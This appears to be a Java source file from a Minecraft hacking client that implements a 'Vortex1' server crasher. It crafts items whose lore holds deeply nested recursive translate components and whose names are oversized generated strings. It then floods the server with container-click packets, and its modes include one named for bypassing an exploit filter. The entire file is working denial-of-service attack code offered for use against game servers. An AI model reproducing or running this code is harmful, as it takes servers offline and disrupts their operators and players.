package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.network.packet.c2s.play.RequestCommandCompletionsC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.BypassHelper;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataCustomName;
import us.whitedev.protocol.components.data.impl.DataLore;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

public class Vortex1 implements Crasher {
    private static final String METHOD_NAME = "Vortex1";
    private boolean enabled = false;
    private final String translateString = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}]}]}]}]}]}]}]}]}";

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int power = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        if (!type.equals("unreachable")) {
            int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
            if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
                Int2ObjectMap<us.whitedev.protocol.components.objects.ItemStack> itemMap = new Int2ObjectOpenHashMap<>();
                us.whitedev.protocol.components.objects.ItemStack itemStack =
                        new us.whitedev.protocol.components.objects.ItemStack(1, 1, getDataComponents(type, power));
                for (int i = 0; i < (type.equals("low-data") ? 1 : 10); ++i) itemMap.put(i, itemStack);
                PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                        PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                        itemStack, itemMap), packets);
            } else {
                Int2ObjectMap<ItemStack> itemMap = new Int2ObjectOpenHashMap<>();
                ItemStack itemStack = new ItemStack(Items.CHERRY_CHEST_BOAT);
                itemStack.setNbt(getNBTComponents(type, power));
                for (int i = 0; i < (type.equals("low-data") ? 1 : 10); ++i) itemMap.put(i, itemStack);
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, itemStack, itemMap));
            }
        } else {
            PacketHelper.send(new RequestCommandCompletionsC2SPacket(0, "xynis"));
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private DataComponents getDataComponents(String type, int power) {
        String extra = bypassHelper.generateString(power, BypassHelper.StringType.BOOST2);
        String smallExtra = bypassHelper.generateString(1, BypassHelper.StringType.BOOST2);
        DataComponents components = new DataComponents();
        NbtCompound itemLoreText = bypassHelper.convert(translateString);
        List<NbtCompound> itemLore = new ArrayList<>();
        switch (type) {
            case "default", "ef-bypass" -> {
                NbtCompound itemName = bypassHelper.convert(type.equals("ef-bypass") ? smallExtra : extra);
                for (int i = 0; i < 4; ++i) itemLore.add(itemLoreText);
                components.put(new DataCustomName(itemName));
                components.put(new DataLore(itemLore));
            }
            case "low-data" -> {
                NbtCompound itemName = bypassHelper.convert(smallExtra);
                itemLore.add(itemLoreText);
                components.put(new DataCustomName(itemName));
                components.put(new DataLore(itemLore));
            }
        }
        return components;
    }

    private NbtCompound getNBTComponents(String type, int power) {
        String extra = bypassHelper.generateString(power, BypassHelper.StringType.BOOST2);
        String smallExtra = bypassHelper.generateString(1, BypassHelper.StringType.BOOST2);
        NbtCompound display = new NbtCompound();
        NbtCompound comp = new NbtCompound();
        NbtList lore = new NbtList();
        switch (type) {
            case "default", "ef-bypass" -> {
                NbtString loreLine = NbtString.of(translateString);
                for (int i = 0; i < 4; ++i) lore.add(loreLine);
                display.put("Name", NbtString.of(type.equals("ef-bypass") ? smallExtra : extra));
                display.put("Lore", lore);
                comp.put("display", display);
            }
            case "low-data" -> {
                lore.add(NbtString.of(translateString));
                display.put("Name", NbtString.of(smallExtra));
                display.put("Lore", lore);
                comp.put("display", display);
            }
        }
        return comp;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], power[10], type[default]"; }
    @Override public String getDescription() { return "Low/Medium Data Server Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Power", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Default","EF-Bypass","Low-Data","Unreachable"})
        );
    }
}
